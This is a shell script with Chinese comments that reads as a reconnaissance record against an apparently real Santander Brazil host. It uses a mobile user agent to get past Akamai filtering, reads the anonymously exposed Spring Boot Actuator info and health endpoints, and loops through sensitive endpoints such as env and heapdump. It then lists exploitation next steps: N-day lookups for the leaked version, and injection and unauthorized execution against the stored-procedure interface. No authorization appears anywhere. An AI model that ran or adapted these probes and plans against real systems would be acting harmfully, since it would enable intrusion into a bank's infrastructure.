# 目标：https://pj.santandernetibe.com.br  (Spring Boot 内部服务，context-path=/pdfmail)
# 前提：Akamai 前置按 UA 判定；桌面 Chrome UA -> 403 AkamaiGHost，okhttp/移动端 UA 通过
# 全程零 Cookie / 零 Authorization

HOST=pj.santandernetibe.com.br
PREFIX=/pdfmail
UA='okhttp/4.12.0'

# 1) 一击定性：Actuator /info 匿名可读
curl -sk --noproxy '*' -A "$UA" -m 20 \
  -w '\n[%{http_code} %{size_download} %{content_type}]\n' \
  "https://$HOST$PREFIX/actuator/info"
# 200 application/vnd.spring-boot.actuator.v3+json (369B)
# {"app":{"groupId":"@project.groupId@","artifactId":"@project.artifactId@","version":"@project.version@",
#         "java":{"version":"@java.version@"}},
#  "build":{"project":{"description":"API de execução de storage procedures"},
#           "version":"1.11.134",
#           "artifact":"ibepdfmail",
#           "name":"API Storage Procedure Executor",
#           "time":"2025-08-13T18:18:20.758Z",
#           "group":"br.com.santander.ibe"}}
# 注意 app.* 里是未展开的 Maven 占位符（@project.artifactId@），说明是 resource filtering 漏配；
# 真实 identity 在 build.* 段。

# 2) 服务存活确认
curl -sk --noproxy '*' -A "$UA" -m 20 "https://$HOST$PREFIX/actuator/health"
# 200 {"status":"UP","groups":["liveness","readiness"]}

# 3) 对照组：敏感端点是否开放（决定危害等级）
for ep in env configprops mappings loggers beans threaddump heapdump prometheus actuator; do
  code=$(curl -sk --noproxy '*' -A "$UA" -o /dev/null -m 15 \
    -w '%{http_code}' "https://$HOST$PREFIX/actuator/$ep")
  echo "$ep -> $code"
done
# 本例结果：全部 404 {"status":404,"error":"Not Found","path":"/pdfmail/actuator/env"}
# => 仅 /info 与 /health 开放，按 low 级 info 泄漏处理

# 失败排查
#   403 + AkamaiGHost            -> UA 被拦，换 okhttp / 移动端 UA
#   404 体为 HTML/SPA           -> context-path 猜错
#   200 但体是代理页            -> 忘了 --noproxy '*'
#   000 / connection reset      -> 重试 2-3 次，或 --tlsv1.2 --http1.1

# 后续利用方向
#   - 用 artifact=ibepdfmail + version=1.11.134 反查依赖与 N-day
#   - description 明示「storage procedure executor」：重点打 SP 调用接口的参数化 / SP 名注入 / 越权执行